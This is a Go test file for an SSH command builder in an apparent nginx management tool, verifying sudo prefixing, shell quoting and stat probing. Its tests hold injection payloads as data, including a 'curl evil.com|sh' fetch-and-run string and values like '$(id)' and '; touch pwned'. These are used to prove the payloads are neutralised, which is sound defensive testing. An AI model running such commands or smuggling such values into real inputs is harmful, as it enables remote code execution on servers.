package ssh

import (
	"os"
	"os/exec"
	"strings"
	"testing"
)

func TestBuildCommand_NoSudoForBareNginxV(t *testing.T) {
	cfg := Config{SudoPrefix: "sudo -n", SystemctlPath: "/bin/systemctl", NginxSbinPath: "/usr/sbin/nginx"}
	got := buildCommand(cfg, "/usr/sbin/nginx", []string{"-V"})
	want := "/usr/sbin/nginx -V"
	if got != want {
		t.Errorf("buildCommand(nginx -V) = %q, want %q", got, want)
	}
}

func TestBuildCommand_SudoForReload(t *testing.T) {
	cfg := Config{SudoPrefix: "sudo -n", SystemctlPath: "/bin/systemctl", NginxSbinPath: "/usr/sbin/nginx"}
	got := buildCommand(cfg, "/bin/systemctl", []string{"reload", "nginx.service"})
	want := "sudo -n /bin/systemctl reload nginx.service"
	if got != want {
		t.Errorf("buildCommand(systemctl reload) = %q, want %q", got, want)
	}
}

func TestBuildCommand_SudoForNginxT(t *testing.T) {
	cfg := Config{SudoPrefix: "sudo -n", SystemctlPath: "/bin/systemctl", NginxSbinPath: "/usr/sbin/nginx"}
	got := buildCommand(cfg, "/usr/sbin/nginx", []string{"-t"})
	want := "sudo -n /usr/sbin/nginx -t"
	if got != want {
		t.Errorf("buildCommand(nginx -t) = %q, want %q", got, want)
	}
}

func TestBuildCommand_NoSudoForIsActive(t *testing.T) {
	cfg := Config{SudoPrefix: "sudo -n", SystemctlPath: "/bin/systemctl", NginxSbinPath: "/usr/sbin/nginx"}
	got := buildCommand(cfg, "/bin/systemctl", []string{"is-active", "nginx.service"})
	want := "/bin/systemctl is-active nginx.service"
	if got != want {
		t.Errorf("buildCommand(systemctl is-active) = %q, want %q", got, want)
	}
}

func TestBuildCommand_ShellEscape(t *testing.T) {
	cfg := Config{SystemctlPath: "/bin/systemctl"}
	got := buildCommand(cfg, "echo", []string{"hello world", "with'quote"})
	want := `echo 'hello world' 'with'\''quote'`
	if got != want {
		t.Errorf("buildCommand(escape) = %q, want %q", got, want)
	}
}

func TestBuildCommand_SudoPrefixInjectionIsQuoted(t *testing.T) {
	cfg := Config{SudoPrefix: "sudo -n; curl evil.com|sh; sudo -n", SystemctlPath: "/bin/systemctl", NginxSbinPath: "/usr/sbin/nginx"}
	got := buildCommand(cfg, "/usr/sbin/nginx", []string{"-t"})
	// Each whitespace-separated token must be individually quoted; metacharacters cannot escape.
	// Tokens: "sudo", "-n;", "curl", "evil.com|sh;", "sudo", "-n"
	// ShellQuote leaves safe tokens bare and single-quotes tokens containing shell metacharacters.
	want := `sudo '-n;' curl 'evil.com|sh;' sudo -n /usr/sbin/nginx -t`
	if got != want {
		t.Errorf("buildCommand(injection) =\n  %q\nwant\n  %q", got, want)
	}
}

// CodeQL flags buildCommand as a command-injection sink because the string
// reaches a remote shell. ShellQuote is the sanitizer, so prove it by running
// the result through a real shell and checking the argument survives intact.
func TestBuildCommandNeutralisesShellMetacharacters(t *testing.T) {
	for _, payload := range []string{
		"/etc/nginx/nginx.conf; id",
		"$(id)",
		"`id`",
		"a'b",
		"x\"y",
		"| id",
		"&& id",
		"$IFS",
	} {
		t.Run(payload, func(t *testing.T) {
			// echo is a stand-in for the remote command; what matters is that
			// the shell receives the payload as one literal argument.
			cmd := buildCommand(Config{}, "echo", []string{payload})

			out, err := exec.Command("/bin/sh", "-c", cmd).Output()
			if err != nil {
				t.Fatalf("running %q: %v", cmd, err)
			}
			if got := strings.TrimRight(string(out), "\n"); got != payload {
				t.Fatalf("payload was interpreted by the shell.\n  command: %s\n  want: %q\n  got:  %q",
					cmd, payload, got)
			}
		})
	}
}

// /usr/bin/test only exists on Linux, so the existence probe must use the
// /bin/test path that both Linux and macOS hosts provide. The path itself
// travels on stdin, never on the command line the login shell parses.
func TestStatCommandUsesPortableTestBinary(t *testing.T) {
	name, args, script, ok := statCommand("/var/run/nginx.pid")
	if !ok {
		t.Fatal("statCommand() refused a plain path")
	}
	if !strings.Contains(script, "exec /bin/test -e \"$p\"") {
		t.Fatalf("statCommand() script = %q, want a /bin/test -e probe", script)
	}
	got := buildCommand(Config{SudoPrefix: "sudo -n"}, name, args)
	if got != "/bin/sh -s" {
		t.Fatalf("buildCommand(stat) = %q, want the unprivileged constant /bin/sh -s", got)
	}
}

// Stat's command line is the same constant whatever the path, so a path
// holding syntax of csh, tcsh, fish or sh reaches no login shell, and the
// script on stdin hands it to test(1) as one literal argument.
func TestStatCommandKeepsThePathOffTheCommandLine(t *testing.T) {
	dir := t.TempDir()
	for _, name := range []string{
		"plain",
		"semi; touch pwned",
		"$(touch pwned)",
		"`touch pwned`",
		"quote'd",
		`double"d`,
		"back\\slash",
		"  leading space",
		"!history",
		"NGINX_UI_STAT_PATH_END x",
	} {
		t.Run(name, func(t *testing.T) {
			path := dir + "/" + name
			cmdName, args, script, ok := statCommand(path)
			if !ok {
				t.Fatal("statCommand() refused the path")
			}
			if line := buildCommand(Config{SudoPrefix: "sudo -n"}, cmdName, args); line != "/bin/sh -s" {
				t.Fatalf("command line = %q, want the constant /bin/sh -s", line)
			}

			run := func() error {
				cmd := exec.Command(cmdName, args...)
				cmd.Dir = dir
				cmd.Stdin = strings.NewReader(script)
				return cmd.Run()
			}
			if err := run(); err == nil {
				t.Fatal("a missing path was reported present")
			}
			if err := os.WriteFile(path, nil, 0o600); err != nil {
				t.Fatal(err)
			}
			if err := run(); err != nil {
				t.Fatalf("an existing path was reported missing: %v", err)
			}
			if _, err := os.Stat(dir + "/pwned"); err == nil {
				t.Fatal("the path was run as shell syntax")
			}
		})
	}

	for _, path := range []string{"", "/a\nb", "/a\rb", "/a\x00b", statPathEnd} {
		if _, _, _, ok := statCommand(path); ok {
			t.Fatalf("statCommand(%q) accepted a path it cannot carry", path)
		}
	}
}

// ShellQuote is shared with the setup snippets, so its exact output is part
// of what operators paste into a root shell.
func TestShellQuote(t *testing.T) {
	tests := []struct {
		in, want string
	}{
		{"", "''"},
		{"/usr/sbin/nginx", "/usr/sbin/nginx"},
		{"nginx.service", "nginx.service"},
		{"user@host:22", "user@host:22"},
		{"hello world", "'hello world'"},
		{"it's", `'it'\''s'`},
		{"ssh-ed25519 AAAA nginx-ui@generated", "'ssh-ed25519 AAAA nginx-ui@generated'"},
		{"$(id)", "'$(id)'"},
	}
	for _, tt := range tests {
		t.Run(tt.in, func(t *testing.T) {
			if got := ShellQuote(tt.in); got != tt.want {
				t.Errorf("ShellQuote(%q) = %s, want %s", tt.in, got, tt.want)
			}
		})
	}
}
